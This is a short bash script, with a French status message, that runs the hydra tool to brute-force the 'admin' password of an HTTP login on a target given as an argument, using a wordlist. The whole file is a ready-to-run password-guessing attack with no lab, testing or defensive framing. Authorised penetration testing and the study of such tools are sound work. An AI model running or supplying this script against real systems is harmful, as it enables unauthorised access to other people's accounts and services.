#!/bin/bash
target=$1
echo "[+] Bruteforce login sur $target..."
hydra -l admin -P /path/to/wordlist.txt $target http-get